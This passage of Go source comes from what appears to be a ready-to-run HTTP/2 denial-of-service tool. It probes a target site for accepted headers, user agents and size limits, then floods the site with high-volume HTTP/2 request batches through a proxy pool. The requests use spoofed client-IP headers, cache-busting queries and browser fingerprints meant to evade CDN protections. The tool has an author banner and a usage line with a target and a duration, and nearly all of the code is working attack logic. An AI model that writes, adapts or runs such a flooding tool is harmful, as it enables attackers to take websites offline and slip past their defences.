	sizes := []int{64, 128, 256, 512, 1024, 2048, 4096, 8192}
	berhasil := 0
	for _, size := range sizes {
		testPath := path + "?big=" + strings.Repeat("x", size)
		st, err := pc.request("HEAD", testPath, []headerItem{{"user-agent", "Mozilla/5.0"}})
		if err != nil {
			break
		}
		if http1Status(st) {
			berhasil = size
		} else {
			break
		}
	}
	return berhasil
}

func PMH(host, path string) int {
	pc := &probeConn{host: host}
	defer pc.close()
	sizes := []int{512, 1024, 2048, 4096, 8192, 16384}
	berhasil := 0
	for _, size := range sizes {
		h := []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{"x-large-data", strings.Repeat("x", size)},
		}
		st, err := pc.request("HEAD", path, h)
		if err != nil {
			break
		}
		if http1Status(st) {
			berhasil = size
		} else {
			break
		}
	}
	return berhasil
}

func PHR(host, path string) supportedHeaders {
	pc := &probeConn{host: host}
	defer pc.close()
	names := []string{
		"x-original-url",
		"x-forwarded-host",
		"x-request-id",
		"cdn-loop",
		"cf-connecting-ip",
		"true-client-ip",
	}
	rng := rand.New(rand.NewSource(time.Now().UnixNano()))
	fake := fmt.Sprintf("%d.%d.%d.%d", rng.Intn(256), rng.Intn(256), rng.Intn(256), rng.Intn(256))
	var result supportedHeaders
	for _, h := range names {
		var v string
		switch h {
		case "x-original-url":
			v = "/" + RST(rng, 8)
		case "x-forwarded-host":
			v = host
		case "x-request-id":
			v = strconv.FormatInt(rng.Int63(), 16)
		case "cdn-loop":
			v = "cloudflare"
		case "cf-connecting-ip", "true-client-ip":
			v = fake
		}
		st, err := pc.request("HEAD", path, []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{h, v},
		})
		ok := err == nil && http1Status(st)
		switch h {
		case "x-original-url":
			result.OriginalURL = ok
		case "x-forwarded-host":
			result.ForwardedHost = ok
		case "x-request-id":
			result.RequestID = ok
		case "cdn-loop":
			result.CDNLoop = ok
		case "cf-connecting-ip":
			result.CFConnecting = ok
		case "true-client-ip":
			result.TrueClientIP = ok
		}
	}
	return result
}

func HSUPPORT(host string) string {
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	c, err := dialTLSWithRetry(ctx, host, []string{"h2", "http/1.1"}, 3)
	if err != nil {
		return "unknown"
	}
	defer c.Close()
	proto := c.ConnectionState().NegotiatedProtocol
	switch proto {
	case "h2":
		return "H2"
	case "http/1.1":
		return "H1"
	}
	return "H3"
}

func ORIGIN(host, path string) []string {
	pc := &probeConn{host: host}
	defer pc.close()
	candidates := []string{
		"https://" + host,
		"https://www.google.com",
		"https://www.bing.com",
		"https://www.yahoo.com",
		"",
	}
	var valid []string
	for _, origin := range candidates {
		h := []headerItem{{"user-agent", "Mozilla/5.0"}}
		if origin != "" {
			h = append(h, headerItem{"origin", origin})
		}
		st, err := pc.request("HEAD", path, h)
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, origin)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, "https://"+host)
	}
	return valid
}

func UA_TEST(host, path string) []string {
	pc := &probeConn{host: host}
	defer pc.close()
	uas := []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36 Edg/145.0.0.0",
	}
	var valid []string
	for _, ua := range uas {
		st, err := pc.request("HEAD", path, []headerItem{{"user-agent", ua}})
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, ua)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, uas[0])
	}
	return valid
}

func REFFERER(host, path string) []string {
	pc := &probeConn{host: host}
	defer pc.close()
	refs := []string{
		"https://" + host + "/",
		"https://www.google.com/search?q=" + host,
		"https://www.bing.com/search?q=" + host,
		"https://www.yahoo.com/search?p=" + host,
		"",
	}
	var valid []string
	for _, ref := range refs {
		h := []headerItem{{"user-agent", "Mozilla/5.0"}}
		if ref != "" {
			h = append(h, headerItem{"referer", ref})
		}
		st, err := pc.request("HEAD", path, h)
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, ref)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, "https://"+host+"/")
	}
	return valid
}

func ENCOD(host, path string) []string {
	pc := &probeConn{host: host}
	defer pc.close()
	encs := []string{"gzip, deflate, br", "gzip, deflate", "gzip", "br", "identity"}
	var valid []string
	for _, enc := range encs {
		st, err := pc.request("HEAD", path, []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{"accept-encoding", enc},
		})
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, enc)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, "gzip, deflate, br")
	}
	return valid
}

func CACH(host, path string) []string {
	pc := &probeConn{host: host}
	defer pc.close()
	ccs := []string{"no-cache", "no-store", "max-age=0", "must-revalidate"}
	var valid []string
	for _, cc := range ccs {
		st, err := pc.request("HEAD", path, []headerItem{
			{"user-agent", "Mozilla/5.0"},
			{"cache-control", cc},
		})
		if err != nil {
			continue
		}
		if http1Status(st) {
			valid = append(valid, cc)
		}
	}
	if len(valid) == 0 {
		valid = append(valid, "no-cache")
	}
	return valid
}

type H2Conn struct {
	tlsConn              *tls.Conn
	encoder              *HpackEncoder
	writeMu              sync.Mutex
	streamID             uint32
	closed               int32
	goaway               int32
	maxFrameSize         uint32
	maxConcurrentStreams uint32
	maxHeaderListSize    uint32
	activeStreams        int32
	streamDoneCh         chan struct{}
}

func openH2Conn(ctx context.Context, host string, proxy *url.URL) (*H2Conn, error) {
	c, err := dialTLS(ctx, host, []string{"h2"}, proxy)
	if err != nil {
		return nil, err
	}

	disarm := closeOnCancel(ctx, c)
	defer disarm()

	if c.ConnectionState().NegotiatedProtocol != "h2" {
		c.Close()
		return nil, fmt.Errorf("alpn h2 refused")
	}
	if _, err := c.Write(preface); err != nil {
		c.Close()
		return nil, err
	}
	if _, err := c.Write(settingsFrm); err != nil {
		c.Close()
		return nil, err
	}

	c.SetReadDeadline(time.Now().Add(5 * time.Second))
	var hdr [9]byte
	if _, err := io.ReadFull(c, hdr[:]); err != nil {
		c.Close()
		return nil, err
	}
	length := binary.BigEndian.Uint32(hdr[0:4]) >> 8
	if hdr[3] != 0x04 {
		c.Close()
		return nil, fmt.Errorf("expected SETTINGS got %d", hdr[3])
	}

	maxEncoderTable := 4096
	maxFrameSize := uint32(16384)
	maxConcurrentStreams := uint32(100)
	maxHeaderListSize := uint32(0)
	if length > 0 {
		payload := make([]byte, length)
		if _, err := io.ReadFull(c, payload); err != nil {
			c.Close()
			return nil, err
		}
		for i := 0; i+6 <= len(payload); i += 6 {
			id := binary.BigEndian.Uint16(payload[i : i+2])
			val := binary.BigEndian.Uint32(payload[i+2 : i+6])
			switch id {
			case 0x01:
				if int(val) < maxEncoderTable {
					maxEncoderTable = int(val)
				}
			case 0x03:
				if val > 0 && val <= 10000 {
					maxConcurrentStreams = val
				}
			case 0x05:
				if val >= 16384 && val <= 16777215 {
					maxFrameSize = val
				}
			case 0x06:
				if val > 0 && (maxHeaderListSize == 0 || val < maxHeaderListSize) {
					maxHeaderListSize = val
				}
			}
		}
	}

	if _, err := c.Write(settingsAck); err != nil {
		c.Close()
		return nil, err
	}
	if _, err := c.Write(connWindowUpdate); err != nil {
		c.Close()
		return nil, err
	}
	c.SetReadDeadline(time.Time{})

	enc := NewHpackEncoder()
	if maxEncoderTable > 0 && maxEncoderTable < enc.maxSize {
		enc.maxSize = maxEncoderTable
	}

	return &H2Conn{
		tlsConn:              c,
		encoder:              enc,
		maxFrameSize:         maxFrameSize,
		maxConcurrentStreams: maxConcurrentStreams,
		maxHeaderListSize:    maxHeaderListSize,
		streamDoneCh:         make(chan struct{}, 1),
	}, nil
}

func (c *H2Conn) isClosed() bool { return atomic.LoadInt32(&c.closed) == 1 }
func (c *H2Conn) hadGoaway() bool { return atomic.LoadInt32(&c.goaway) > 0 }

func (c *H2Conn) close() {
	if atomic.CompareAndSwapInt32(&c.closed, 0, 1) {
		c.tlsConn.Close()
	}
}

func (c *H2Conn) nextStreamID() uint32 {
	for {
		cur := atomic.LoadUint32(&c.streamID)
		var next uint32
		if cur == 0 || cur+2 > MaxStreamID {
			next = 1
		} else {
			next = cur + 2
		}
		if atomic.CompareAndSwapUint32(&c.streamID, cur, next) {
			return next
		}
	}
}

func (c *H2Conn) signalStreamDone() {
	atomic.AddInt32(&c.activeStreams, -1)
	select {
	case c.streamDoneCh <- struct{}{}:
	default:
	}
}

func (c *H2Conn) drain(ctx context.Context) {
	hdr := make([]byte, 9)
	buf := make([]byte, DrainBufSize)

	for ctx.Err() == nil && !c.isClosed() {
		c.tlsConn.SetReadDeadline(time.Now().Add(30 * time.Second))
		if _, err := io.ReadFull(c.tlsConn, hdr); err != nil {
			c.close()
			return
		}
		length := binary.BigEndian.Uint32(hdr[0:4]) >> 8
		ftype := hdr[3]
		flags := hdr[4]
		streamID := binary.BigEndian.Uint32(hdr[5:9]) & 0x7fffffff

		var payload []byte
		if length > 0 {
			if length > uint32(len(buf)) {
				remaining := length
				for remaining > 0 {
					chunk := remaining
					if chunk > uint32(len(buf)) {
						chunk = uint32(len(buf))
					}
					if _, err := io.ReadFull(c.tlsConn, buf[:chunk]); err != nil {
						c.close()
						return
					}
					remaining -= chunk
				}
			} else {
				payload = buf[:length]
				if _, err := io.ReadFull(c.tlsConn, payload); err != nil {
					c.close()
					return
				}
			}
		}

		switch ftype {
		case 0x00:
			if flags&0x01 != 0 && streamID > 0 {
				c.signalStreamDone()
			}
		case 0x01:
			if flags&0x01 != 0 && streamID > 0 {
				c.signalStreamDone()
			}
		case 0x03:
			atomic.AddInt64(&statRST, 1)
			if streamID > 0 {
				c.signalStreamDone()
			}
			if len(payload) >= 4 {
				errCode := binary.BigEndian.Uint32(payload[0:4])
				key := fmt.Sprintf("rst-%x", errCode)
				logOnce(key, "[RST_STREAM] stream=%d err=0x%x (%s)", streamID, errCode, h2ErrName(errCode))
			}
		case 0x04:
			if flags&0x01 == 0 {
				if len(payload) >= 6 {
					for i := 0; i+6 <= len(payload); i += 6 {
						id := binary.BigEndian.Uint16(payload[i : i+2])
						val := binary.BigEndian.Uint32(payload[i+2 : i+6])
						switch id {
						case 0x03:
							if val > 0 && val <= 10000 {
								atomic.StoreUint32(&c.maxConcurrentStreams, val)
							}
						case 0x05:
							if val >= 16384 && val <= 16777215 {
								atomic.StoreUint32(&c.maxFrameSize, val)
							}
						case 0x06:
							if val > 0 {
								atomic.StoreUint32(&c.maxHeaderListSize, val)
							}
						}
					}
				}
				c.writeMu.Lock()
				c.tlsConn.Write(settingsAck)
				c.writeMu.Unlock()
			}
		case 0x06:
			if flags&0x01 == 0 && len(payload) == 8 {
				var pong [17]byte
				binary.BigEndian.PutUint32(pong[0:4], 8<<8|0x06)
				pong[4] = 0x01
				copy(pong[9:17], payload)
				c.writeMu.Lock()
				c.tlsConn.Write(pong[:])
				c.writeMu.Unlock()
			}
		case 0x07:
			atomic.StoreInt32(&c.goaway, 1)
			atomic.AddInt64(&statGOAWAY, 1)
			if len(payload) >= 8 {
				lastStream := binary.BigEndian.Uint32(payload[0:4]) & 0x7fffffff
				errCode := binary.BigEndian.Uint32(payload[4:8])
				key := fmt.Sprintf("goaway-%x", errCode)
				logOnce(key, "[GOAWAY] last_stream=%d err=0x%x (%s)", lastStream, errCode, h2ErrName(errCode))
			}
			c.close()
			return
		}
	}
}

func (c *H2Conn) writeRaw(data []byte) error {
	if c.isClosed() {
		return fmt.Errorf("closed")
	}
	c.writeMu.Lock()
	c.tlsConn.SetWriteDeadline(time.Now().Add(5 * time.Second))
	_, err := c.tlsConn.Write(data)
	c.tlsConn.SetWriteDeadline(time.Time{})
	c.writeMu.Unlock()
	if err != nil {
		c.close()
	}
	return err
}

func pick(rng *rand.Rand, s []string) string {
	if len(s) == 0 {
		return ""
	}
	return s[rng.Intn(len(s))]
}

func generateRequest(rng *rand.Rand, host, path, cookie string, cfg probeConfig, maxHeaderList uint32) []headerItem {
	prof := PFS[rng.Intn(len(PFS))]

	isFirefox := prof.SecChUa == ""

	ua := pick(rng, cfg.ValidUAs)
	if ua == "" {
		ua = prof.UA
	}

	enc := prof.Encoding
	encValid := false
	for _, e := range cfg.ValidEncodings {
		if e == enc {
			encValid = true
			break
		}
	}
	if !encValid {
		enc = pick(rng, cfg.ValidEncodings)
		if enc == "" {
			enc = prof.Encoding
		}
	}

	cc := pick(rng, cfg.ValidCache)
	if cc == "" {
		cc = "no-cache"
	}
	origin := pick(rng, cfg.ValidOrigins)
	referer := pick(rng, cfg.ValidReferers)

	var secFetchMode, secFetchDest, secFetchUser string
	switch rng.Intn(10) {
	case 0, 1, 2, 3, 4:
		secFetchMode = "no-cors"
		secFetchDest = "empty"
	case 5, 6, 7:
		secFetchMode = "cors"
		secFetchDest = "empty"
	default:
		secFetchMode = "navigate"
		secFetchDest = "document"
		secFetchUser = "?1"
	}

	final := path
	if rng.Intn(4) == 0 {
		if strings.HasSuffix(final, "/") {
			final += "/"
		} else {
			final += "//"
		}
	}

	var q strings.Builder
	n := 1 + rng.Intn(2)
	for i := 0; i < n; i++ {
		if i > 0 {
			q.WriteByte('&')
		}
		key := CBP[rng.Intn(len(CBP))]
		val := strconv.FormatInt(rng.Int63(), 10)
		q.WriteString(key)
		q.WriteByte('=')
		q.WriteString(val)
	}

	if cfg.MaxPath > 0 && rng.Intn(2) == 0 {
		currentLen := len(final) + 1 + q.Len() + len("&big=")
		if cfg.MaxPath > currentLen+64 {
			maxPad := cfg.MaxPath - currentLen
			padSize := 64 + rng.Intn(maxPad-64)
			q.WriteString("&big=")
			q.WriteString(RST(rng, padSize))
		}
	} else if rng.Intn(100) < 40 {
		q.WriteString("&big=")
		q.WriteString(RST(rng, 10+rng.Intn(21)))
	}

	if rng.Intn(10) == 0 {
		q.WriteByte('&')
		q.WriteString(RST(rng, 8))
		q.WriteByte('=')
		q.WriteString(RST(rng, 12))
	}
	final += "?" + q.String()

	var secFetchSite string
	switch secFetchMode {
	case "navigate":
		if origin == "https://"+host || referer == "https://"+host+"/" {
			secFetchSite = "same-origin"
		} else if referer != "" {
			secFetchSite = "cross-site"
		} else {
			secFetchSite = "none"
		}
	default:
		if origin == "https://"+host {
			secFetchSite = "same-origin"
		} else {
			secFetchSite = "cross-site"
		}
	}

	var h []headerItem

	if isFirefox {
		h = []headerItem{
			{":method", "GET"},
			{":path", final},
			{":authority", host},
			{":scheme", "https"},
		}
		h = append(h, headerItem{"user-agent", ua})
		h = append(h, headerItem{"accept", prof.Accept})
		h = append(h, headerItem{"accept-language", prof.Lang})
		h = append(h, headerItem{"accept-encoding", enc})
		h = append(h, headerItem{"sec-fetch-dest", secFetchDest})
		h = append(h, headerItem{"sec-fetch-mode", secFetchMode})
		h = append(h, headerItem{"sec-fetch-site", secFetchSite})
		if secFetchUser != "" {
			h = append(h, headerItem{"sec-fetch-user", secFetchUser})
		}
	} else {
		h = []headerItem{
			{":method", "GET"},
			{":authority", host},
			{":scheme", "https"},
			{":path", final},
		}
		if prof.SecChUa != "" {
			h = append(h,
				headerItem{"sec-ch-ua", prof.SecChUa},
				headerItem{"sec-ch-ua-mobile", prof.SecChUaMov},
				headerItem{"sec-ch-ua-platform", prof.SecChUaPlat},
			)
		}
		h = append(h, headerItem{"user-agent", ua})
		h = append(h, headerItem{"accept", prof.Accept})
		h = append(h, headerItem{"sec-fetch-site", secFetchSite})
		h = append(h, headerItem{"sec-fetch-mode", secFetchMode})
		if secFetchUser != "" {
			h = append(h, headerItem{"sec-fetch-user", secFetchUser})
		}
		h = append(h, headerItem{"sec-fetch-dest", secFetchDest})
		h = append(h, headerItem{"accept-encoding", enc})
		h = append(h, headerItem{"accept-language", prof.Lang})
	}

	h = append(h, headerItem{"cache-control", cc})

	if rng.Intn(3) == 0 {
		h = append(h, headerItem{"if-modified-since", ifModifiedSince})
	}

	h = append(h, headerItem{"range", "bytes=0-"})
	h = append(h, headerItem{"if-none-match", `"` + RST(rng, 16) + `"`})

	if origin != "" {
		h = append(h, headerItem{"origin", origin})
	}
	if referer == "" {
		switch origin {
		case "https://www.google.com":
			referer = "https://www.google.com/search?q=" + host
		case "https://www.bing.com":
			referer = "https://www.bing.com/search?q=" + host
		case "https://www.yahoo.com":
			referer = "https://www.yahoo.com/search?p=" + host
		case "https://" + host:
			referer = "https://" + host + "/"
		}
	}
	if referer != "" {
		h = append(h, headerItem{"referer", referer})
	}

	if prof.DNT != "" {
		h = append(h, headerItem{"dnt", prof.DNT})
	}
	if rng.Intn(4) == 0 {
		h = append(h, headerItem{"te", "trailers"})
	}
	if rng.Intn(3) == 0 {
		h = append(h, headerItem{"x-cache-buster", strconv.FormatInt(rng.Int63(), 16)})
	}
	if secFetchMode == "cors" {
		h = append(h, headerItem{"access-control-request-method", "GET"})
	}

	if cfg.Supported.OriginalURL && rng.Intn(3) == 0 {
		h = append(h, headerItem{"x-original-url", "/" + RST(rng, 8)})
	}
	if cfg.Supported.ForwardedHost && rng.Intn(3) == 0 {
		h = append(h, headerItem{"x-forwarded-host", host})
	}
	if cfg.Supported.RequestID && rng.Intn(3) == 0 {
		h = append(h, headerItem{"x-request-id", strconv.FormatInt(rng.Int63(), 16)})
	}
	if cfg.Supported.CDNLoop && rng.Intn(4) == 0 {
		h = append(h, headerItem{"cdn-loop", "cloudflare"})
	}
	if cfg.Supported.CFConnecting && rng.Intn(4) == 0 {
		h = append(h, headerItem{"cf-connecting-ip", fakeIP(rng)})
	}
	if cfg.Supported.TrueClientIP && rng.Intn(4) == 0 {
		h = append(h, headerItem{"true-client-ip", fakeIP(rng)})
	}

	if rng.Intn(3) == 0 {
		if rng.Intn(2) == 0 {
			h = append(h, headerItem{"x-forwarded-for", fakeIP(rng)})
		} else {
			h = append(h, headerItem{"x-forwarded-for", fakeIP(rng) + ", " + fakeIP(rng)})
		}
	}
	if rng.Intn(3) == 0 {
		h = append(h, headerItem{"x-real-ip", fakeIP(rng)})
	}

	if cfg.MaxHeader > 0 && rng.Intn(3) == 0 {
		maxVal := cfg.MaxHeader - 20
		if maxVal > 2048 {
			maxVal = 2048
		}
		if maxHeaderList > 0 {
			limit := int(maxHeaderList) - 1500
			if limit < maxVal {
				maxVal = limit
			}
		}
		if maxVal > 512 {
			size := 512 + rng.Intn(maxVal-512)
			h = append(h, headerItem{"x-large-data", RST(rng, size)})
		}
	}

	var cookies []string
	if cookie != "" {
		cookies = append(cookies, cookie)
	}
	for _, name := range COOKIES {
		if rng.Intn(2) == 0 {
			cookies = append(cookies, name+"="+strconv.FormatInt(rng.Int63(), 16))
		}
	}
	if len(cookies) > 0 {
		h = append(h, headerItem{"cookie", strings.Join(cookies, "; ")})
	}

	return h
}

type pendingReq struct {
	headers []headerItem
	tries   int
}

func trimPending(pending []pendingReq) []pendingReq {
	if len(pending) > MaxPendingQueue {
		return pending[:MaxPendingQueue]
	}
	return pending
}

func attackWorker(ctx context.Context, host, path, cookie string, cfg probeConfig, wg *sync.WaitGroup) {
	defer wg.Done()
	rng := rand.New(rand.NewSource(time.Now().UnixNano() + rand.Int63()))

	var pending []pendingReq

	for ctx.Err() == nil {
		conn, err := openH2Conn(ctx, host, pickProxy(rng))
		if err != nil {
			if ctx.Err() == nil {
				atomic.AddInt64(&statFail, 1)
			}
			backoff := 500*time.Millisecond + time.Duration(rng.Intn(1000))*time.Millisecond
			select {
			case <-ctx.Done():
				return
			case <-time.After(backoff):
			}
			continue
		}

		atomic.AddInt64(&statOpen, 1)
		disarm := closeOnCancel(ctx, conn.tlsConn)
		drainCtx, drainCancel := context.WithCancel(ctx)
		go conn.drain(drainCtx)

		var lastBatch []pendingReq

		for ctx.Err() == nil && !conn.isClosed() {
			maxConc := int(atomic.LoadUint32(&conn.maxConcurrentStreams))
			if maxConc <= 0 {
				maxConc = 100
			}
			batchTarget := BatchSize
			if batchTarget > maxConc {
				batchTarget = maxConc
			}

			var batch []pendingReq
			for len(pending) > 0 && len(batch) < batchTarget {
				p := pending[0]
				pending = pending[1:]
				if p.tries < MaxRetries {
					p.tries++
					batch = append(batch, p)
				}
			}
			mhl := atomic.LoadUint32(&conn.maxHeaderListSize)
			for len(batch) < batchTarget {
				batch = append(batch, pendingReq{
					headers: generateRequest(rng, host, path, cookie, cfg, mhl),
					tries:   0,
				})
			}

			throttled := false
			deadline := time.Now().Add(3 * time.Second)
			for int(atomic.LoadInt32(&conn.activeStreams))+len(batch) > maxConc {
				if time.Now().After(deadline) {
					throttled = true
					break
				}
				select {
				case <-conn.streamDoneCh:
				case <-ctx.Done():
					return
				case <-time.After(100 * time.Millisecond):
				}
			}
			if throttled {
				for _, p := range batch {
					if p.tries < MaxRetries {
						pending = append(pending, p)
					}
				}
				pending = trimPending(pending)
				break
			}

			var wireBuf bytes.Buffer
			mfs := atomic.LoadUint32(&conn.maxFrameSize)
			if mfs == 0 {
				mfs = 16384
			}
			for _, p := range batch {
				var pbuf bytes.Buffer
				conn.encoder.EncodeHeaders(p.headers, &pbuf)
				sid := conn.nextStreamID()
				buildHeadersFrameSafe(sid, pbuf.Bytes(), &wireBuf, mfs)
			}

			atomic.AddInt32(&conn.activeStreams, int32(len(batch)))

			if err := conn.writeRaw(wireBuf.Bytes()); err != nil {
				atomic.AddInt32(&conn.activeStreams, -int32(len(batch)))
				for _, p := range batch {
					if p.tries < MaxRetries {
						pending = append(pending, p)
					}
				}
				pending = trimPending(pending)
				break
			}

			lastBatch = batch
		}

		if len(lastBatch) > 0 && conn.hadGoaway() {
			for _, p := range lastBatch {
				if p.tries < MaxRetries {
					pending = append(pending, p)
				}
			}
			pending = trimPending(pending)
		}

		disarm()
		drainCancel()
		conn.close()
	}
}

func runAttack(tgt string, dur int, cookie string) {
	parsed, err := url.Parse(tgt)
	if err != nil {
		fmt.Println("invalid target")
		return
	}
	host := parsed.Hostname()
	if strings.HasPrefix(host, "www.") {
		host = host[4:]
	}
	path := parsed.Path
	if path == "" {
		path = "/"
	}

	fmt.Println("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")

	cfg := probeConfig{}
	var wg sync.WaitGroup
	wg.Add(9)
	var (
		probeDone int
		probeMu   sync.Mutex
	)
	probe := func(name string, fn func()) {
		defer wg.Done()
		fn()
		probeMu.Lock()
		probeDone++
		d := probeDone
		probeMu.Unlock()
		fmt.Printf("[ Bypassed ] ▶ [ %-10s ] ▶ [ %d%% ]\n", name, (d*100)/9)
	}
	go probe("PMP", func() { cfg.MaxPath = PMP(host, path) })
	go probe("PMH", func() { cfg.MaxHeader = PMH(host, path) })
	go probe("PHR", func() { cfg.Supported = PHR(host, path) })
	go probe("HSP", func() { cfg.HTTPVersion = HSUPPORT(host) })
	go probe("ORIGIN", func() { cfg.ValidOrigins = ORIGIN(host, path) })
	go probe("UA", func() { cfg.ValidUAs = UA_TEST(host, path) })
	go probe("REFFERER", func() { cfg.ValidReferers = REFFERER(host, path) })
	go probe("ENCOD", func() { cfg.ValidEncodings = ENCOD(host, path) })
	go probe("CACHE", func() { cfg.ValidCache = CACH(host, path) })
	wg.Wait()

	fmt.Println("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n")

	fmt.Printf("%s", MASA_DEPAN_NYA)
	fmt.Println("\n:::::::-.  :::::::::      .,~:::::    .:::.")
	fmt.Printf("%s", PUNYA_LU_PUCAT)
	fmt.Println(" ;;,   `';,'`````;;;    ,;;;'````'   ,;'``;.")
	fmt.Printf("%s", PUNYAMU)
	fmt.Println(" `[[     [[    .n[['    [[[          ''  ,['")
	fmt.Printf("%s", PUCAT)
	fmt.Println("  $$,    $$  ,$$P\" cccc $$$          .c$$P'")
	fmt.Printf("%s", MERAH)
	fmt.Println("  888_,o8P',888bo,_     `88bo,__,o, d88 _,oo,")
	fmt.Printf("%s", CANDY)
	fmt.Println("  MMMMP\"`   `\"\"*UMM       \"YUMMMMMP\"MMMUP*\"^^")
	fmt.Printf("%s", HAPUS)
	fmt.Printf("%s━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━%s\n", MERAH, HAPUS)

	printInfo := func(label, value, status string) {
		if status != "" {
			fmt.Printf("%s〇%s %s%s%s %s:%s %s%s%s %s[%s%s%s]\n",
				IJO, HAPUS, PUTIH, label, HAPUS, MERAH, HAPUS,
				PUTIH, value, HAPUS, MERAH, IJO, status, MERAH)
		} else {
			fmt.Printf("%s〇%s %s%s%s %s:%s %s%s%s\n",
				IJO, HAPUS, PUTIH, label, HAPUS, MERAH, HAPUS, PUTIH, value, HAPUS)
		}
	}
	printInfo("Author", "Diz Flyze Ofc              ", "True")
	printInfo("Target", host, "")
	printInfo("Port  ", "443                        ", "True")
	printInfo("Method", "H2-FLUX                    ", "True")
	printInfo("Worker", fmt.Sprintf("%d                       ", Workers), "True")
	printInfo("Batch ", fmt.Sprintf("%d                         ", BatchSize), "True")
	if len(proxyPool) > 0 {
		printInfo("Proxy ", fmt.Sprintf("%-27d", len(proxyPool)), "True")
		printInfo("P-Type", fmt.Sprintf("%-27s", defaultProxyScheme), "True")
	} else {
		printInfo("Proxy ", "DIRECT             ", "")
	}
	printInfo("HTTP  ", fmt.Sprintf("%-24s   ", cfg.HTTPVersion), "True")
	if cookie != "" {
		fmt.Printf("%s〇%s %sCookie%s %s:%s %s                            [%s%s%s]\n",
			IJO, HAPUS, PUTIH, HAPUS, MERAH, HAPUS, MERAH, IJO, "True", MERAH)
	} else {
		fmt.Printf("%s〇%s %sCookie%s %s:%s %s                            [%s%s%s]\n",
			IJO, HAPUS, PUTIH, HAPUS, MERAH, HAPUS, PUTIH, IJO, "None", PUTIH)
	}
	fmt.Printf("%s━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━%s\n", MERAH, HAPUS)

	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(dur)*time.Second)
	defer cancel()

	start := time.Now()
	go func() {
		ticker := time.NewTicker(time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-ctx.Done():
				return
			case <-ticker.C:
				el := int(time.Since(start).Seconds())
				stats := fmt.Sprintf("O:%d F:%d G:%d R:%d",
					atomic.LoadInt64(&statOpen),
					atomic.LoadInt64(&statFail),
					atomic.LoadInt64(&statGOAWAY),
					atomic.LoadInt64(&statRST))
				fmt.Printf("\r%s〇%s %sTime  %s %s:%s %s%02d/%ds%s  [%s]  %s[%s%s%s]\033[K",
					IJO, HAPUS, PUTIH, HAPUS, MERAH, HAPUS,
					PUTIH, el, dur, HAPUS,
					stats,
					MERAH, IJO, "True", MERAH)
			}
		}
	}()

	var wg2 sync.WaitGroup
	for i := 0; i < Workers; i++ {
		wg2.Add(1)
		go attackWorker(ctx, host, path, cookie, cfg, &wg2)
	}

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, syscall.SIGINT, syscall.SIGTERM)
	doneCh := make(chan struct{})
	go func() {
		wg2.Wait()
		close(doneCh)
	}()
	select {
	case <-sig:
		cancel()
		<-doneCh
	case <-doneCh:
	}
	fmt.Println()
	fmt.Printf("[stats] open=%d fail=%d goaway=%d rst=%d\n",
		atomic.LoadInt64(&statOpen),
		atomic.LoadInt64(&statFail),
		atomic.LoadInt64(&statGOAWAY),
		atomic.LoadInt64(&statRST))
}

func main() {
	proxyFlag := flag.String("proxy", "http", "proxy type: http or socks5")
	flag.Parse()

	s := strings.ToLower(*proxyFlag)
	if s == "socks5" || s == "socks5h" {
		defaultProxyScheme = s
	} else {
		defaultProxyScheme = "http"
	}

	loadProxies()

	args := flag.Args()
	if len(args) < 1 {
		fmt.Println("Cara pakai: new.go [-proxy http|socks5] <target> <duration> <cookie>")
		os.Exit(1)
	}

	tgt := args[0]
	dur := 0
	if len(args) >= 2 {
		if d, err := strconv.Atoi(args[1]); err == nil && d > 0 {
			if d > 660 {
				fmt.Println("Durasi maksimal 660s")
				dur = 660
			} else {
				dur = d
			}
		}
	}
	cookie := ""
	if len(args) >= 3 {
		cookie = args[2]
	}
	if dur == 0 {
		dur = 660
	}
	runAttack(tgt, dur, cookie)
}
